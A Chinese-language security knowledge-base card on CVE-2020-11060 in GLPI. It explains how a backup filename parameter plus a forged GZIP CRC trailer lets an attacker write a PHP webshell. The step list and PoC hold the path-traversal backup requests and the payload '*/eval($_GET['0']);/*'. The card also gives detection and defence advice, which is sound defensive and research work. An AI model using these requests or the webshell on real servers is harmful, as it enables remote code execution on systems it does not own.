---
id: web-php-rce-glpi-backup-fichier-gzip-crc-webshell
title: GLPI 0.85-9.4.5 备份 fichier 任意文件名 + GZIP 尾部 CRC 伪造：注释包裹二进制拼出 <?= 短标签写 webshell（CVE-2020-11060）
type: scenario
domain: web
path: web/php/rce
technique: glpi-backup-fichier-gzip-tail-crc-forge-webshell
tags:
- php
- glpi
- backup
- file-write
- gzip
- crc32
- polyglot
- webshell
- rce
- cve-2020-11060
cve:
- CVE-2020-11060
severity: high
confidence: high
affected_versions: 0.85-9.4.5
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V949
  verified_at: '2026-11-18T03:51:14+08:00'
  notes: 已对照原文与 11 张图片核对：affected_versions 0.85-9.4.5 原文明确（CVE 简介段），卡内已按此设置；图02/03 test1.php gzip 二进制回显、图04 MariaDB 313 表且最后一表 glpi_wifinetworks、图05 comment 为 text、图06 <?=/* 十六进制 3c3f3d2f2a、图07 crc32=2f3d3f3c（小端 3c3f3d2f）、图08 大小 1066=0x42a、图09 尾部 01 3c3f3d2f 2a0400 00、图10 时序图、图11 002.php?0=phpinfo() 回显 PHP 7.4.11，均与卡一致。修正一处表述：短标签并非『文件最后 5 字节』，实为尾部 8 字节（CRC32 4 字节 + ISIZE 4 字节）中的前 5 字节（CRC32 全 4 字节 + ISIZE 低字节 0x2a），已改正。dedup 候选 WeGIA 备份文件名命令注入为不同产品/sink，非同链；dup-scan 无涉及本卡 pair。
url: /docs/web/php/rce/web-php-rce-glpi-backup-fichier-gzip-crc-webshell/
draft: false
kb_aliases:
- GLPI 备份 getshell
- CVE-2020-11060
- backup.php fichier 任意文件写入
- GZIP CRC32 伪造短标签
- GZIP 尾部构造 <?=/*
- glpi_wifinetworks comment 写马
---

## 一句话结论

GLPI ≤9.4.5 的 `front/backup.php` 在 SQL 备份模式下把 `$_GET['fichier']` 直接交给 `gzopen($dumpFile, "a")` 作为导出文件名，无目录与扩展名校验；拥有维护特权与 WIFI 网络增改权限的账号可控制备份数据内容，利用 GZIP 文件尾 CRC32/ISIZE 只依赖原始数据这一特性，把备份文件尾的 CRC32 字段 4 字节与 ISIZE 低字节（共 5 字节）构造为 PHP 短标签 `<?=/*`，再向同一文件追加第二个 GZIP 流中的不压缩块写入 `*/eval($_GET['0']);/*`，两次备份拼成一个以二进制垃圾开头、仍能被 PHP 正常解析执行的 webshell。

## 原理

- **文件名任意（写入原语）**：`front/backup.php` 在 `isset($_GET['dump'])` 时把 `$_GET['fichier']` 赋给导出文件名（缺省才用内部生成名），随后 `backupMySql()` 内 `gzopen($dumpFile, "a")` 直接打开该路径。参数无过滤/规范化，传 `../002.php` 即可把 gzip 数据写到 Web 目录的 PHP 文件；`"a"` 追加模式让同名文件可被多段备份持续追加。
- **内容可控（数据原语）**：备份按表导出，共 313 张表；`offsettable` 可指定起始表，设 `312` 时只导出最后一张 `glpi_wifinetworks`。该表 `comment` 字段为 `text`（2¹⁶ 容量），适合放构造数据。入库时 GLPI 的 XSS 过滤器只把 `<`、`>` 替换成 `&lt;`、`&gt;`，不影响无尖括号的填充字符。
- **为什么从 GZIP 尾部做文章**：GZIP 由头部（固定 magic/压缩相关字段）、压缩数据（DEFLATE 块）和尾部（CRC32 4 字节 + ISIZE 4 字节）组成。头部与压缩数据难以控制；尾部 CRC32 是**原始数据**的校验和，ISIZE 是**原始数据**长度的低 32 位，都能通过修改 `comment` 内容与长度间接控制，共 8 字节，足够容纳 PHP 短标签。
- **构造短标签 `<?=/*`**：先把原始数据长度凑到低字节为 `0x2a`（字符 `*`，如长度 1066=0x42A）；再用 CRC 伪造算法（只改原始数据中 4 个字节即可把 CRC32 改成任意值）把 CRC 置为小端字节 `3c 3f 3d 2f`（即 `<?=/`）。这样文件尾部 8 字节（CRC32 4 字节 + ISIZE 4 字节，小端）中的前 5 字节（CRC32 全 4 字节 + ISIZE 低字节 `0x2a`）恰好是 `<?=/*`：`<?=` 短 echo 标签（PHP 5.4 起恒可用，不依赖 short_open_tag）打开 PHP 代码，`/*` 开始块注释，把前后所有二进制垃圾都吞进注释。爆破全可见字符通常不到一分钟。
- **追加不压缩块闭合注释**：DEFLATE 每个块可选未压缩（BTYPE=00）、固定/动态 Huffman 压缩。压缩器会选择更短的类型；通过在 payload 前后填充并爆破，可让压缩器对第二段数据选择不压缩块，于是 `*/eval($_GET['0']);/*` 以明文出现在第二个 GZIP 流中。因 `gzopen` 用 `"a"`，第二次备份追加到同一文件后整体为：`<?=/* <二进制注释内容> */eval($_GET['0']);/* <尾部垃圾>`，访问该 `.php` 即以 `$_GET['0']` 为代码执行。
- **date_mod 时间同步难点**：记录被修改时 `date_mod` 自动更新，会破坏已伪造的 CRC/长度。故需先把备份中 `date_mod` 设为“原始时间+1 分钟”，在 1 分钟窗口内完成 CRC 伪造；届时再修改记录并备份，导出的内容才与伪造结果一致。

## 触发条件

- GLPI 0.85–9.4.5（原文明确标注的受影响区间）。
- 拥有维护特权（maintenance）与新增 WIFI 网络权限的账号；CVE 说明中理论上有 CSRF 路径，但对无账号攻击者利用困难。
- 目标 Web 目录对 PHP 进程可写，且 `fichier` 可带 `../` 指向可执行目录。
- 可修改 `glpi_wifinetworks` 记录并触发 SQL 备份（备份功能本身在后台，或可直接请求 `front/backup.php`）。

## 利用步骤

1. 登录 GLPI（维护权限 + WIFI 网络增改权限），进入 WIFI 网络管理，新建/编辑一条记录，`comment` 先留普通内容。
2. 触发一次 SQL 备份并下载观察内容，取得记录 `id` 与 `date_mod`，同步本地时间；备份请求形如：

   ```http
   GET /glpi/front/backup.php?fichier=../002.php&dump=1&offsettable=312 HTTP/1.1
   Cookie: <GLPI 会话>
   ```

3. 备份现有数据并删除 WIFI 全部记录（降低利用难度，最后可还原）；再新建一条记录。
4. 修改并备份一次得到含该记录的导出片段，把其中 `date_mod` 改为“原始时间+1 分钟”；在延迟窗口内用 CRC 伪造工具调整 `comment`（填充 + 改 4 字节），使备份文件尾部 CRC32 小端为 `3c 3f 3d 2f`、ISIZE 低字节为 `0x2a`，得到形如 `...j~a6aaaa...Vw8,` 的全可见字符 comment。
5. 到达目标时间后，把上述 comment 写入记录并触发备份（`fichier=../002.php&dump=1&offsettable=312`）；此时文件尾部出现 `<?=/*`。
6. 把 `comment` 改为“前后填充 + `*/eval($_GET['0']);/*`”并爆破填充，使第二段备份以不压缩块输出；再次备份到同一文件（仍为 `fichier=../002.php`，追加模式）。
7. 访问 `http://target/glpi/002.php?0=phpinfo();`，页面先输出 gzip 二进制，随后执行 `phpinfo()`（演示环境 PHP 7.4.11/Apache）；把 `0` 换成任意 PHP 代码/一句话即可进一步控制。

## PoC

```http
# 备份到 Web 目录下的 PHP 文件（追加模式）
GET /glpi/front/backup.php?fichier=../002.php&dump=1&offsettable=312 HTTP/1.1
Cookie: <GLPI 会话>

# 两次备份后访问：
GET /glpi/002.php?0=phpinfo();
```

关键构造要点（无独立本地复现，均来自文章演示）：

- 短标签段：`ISIZE` 低字节 `0x2A` + CRC32 小端 `3C 3F 3D 2F` → 文件尾 `<?=/*`；
- webshell 段：不压缩块中的明文 `*/eval($_GET['0']);/*`；
- 工具：CRC 伪造（改原始数据 4 字节强制 CRC）、infgen 检查 DEFLATE 块类型、爆破填充使块类型为 00。

## 变体与关联

- **通用思路**：凡是“用户可控备份/导出文件名 + gzip 压缩输出”的 PHP 程序，都可评估同类 GZIP 尾部构造；同理可把 `<?=/*` 换成其它可在 8 字节尾部内拼出的短标签（`<?=` 恒可用；`<?` 需 short_open_tag 开启）。
- **polyglot 变体**：该技巧本质是 GZIP/PHP 多语言文件；同类“文件内容含二进制 + 注释包裹 + 短标签”的构造可用于日志投毒、压缩包解压落地等场景。
- **同类备份写文件**：PbootCMS 备份 SQLite 结合后台模板 RCE（[[web-php-rce-pbootcms-backup-sqlite-admin-template-rce]]）与 iBOS 备份文件名的命令注入（[[web-php-rce-ibos-database-backup-filename-command-injection]]）为不同缺陷；本卡核心是文件名任意写 + GZIP 尾部布局。
- **修复侧关联**：备份目录若禁止 PHP 解析或导出文件固定命名/固定目录，则该链不成立。

## 检测与防御

- **检测（请求）**：`front/backup.php` 请求中 `fichier` 含 `../`、`/` 或 `.php` 后缀；同一 `fichier` 被连续多次备份（追加模式）；`offsettable` 被固定为最后一表且伴随 WIFI 记录频繁增改。
- **检测（文件/流量）**：Web 目录出现以 gzip magic `1f 8b` 开头的 `.php` 文件；文件含 `<?=/*` 与 `*/eval(` 等特征；对新增 `.php` 的首次访问携带可疑 GET 参数。
- **防御**：`fichier` 只允许白名单文件名并强制固定备份目录，过滤路径分隔符与 `.php` 等可执行后缀；备份目录禁止 PHP 解析、移出 Web 根并限制访问权限；升级到修复版本（受影响区间止于 9.4.5）；最小化维护/WIFI 管理权限并审计账号行为；备份文件完整性监控。
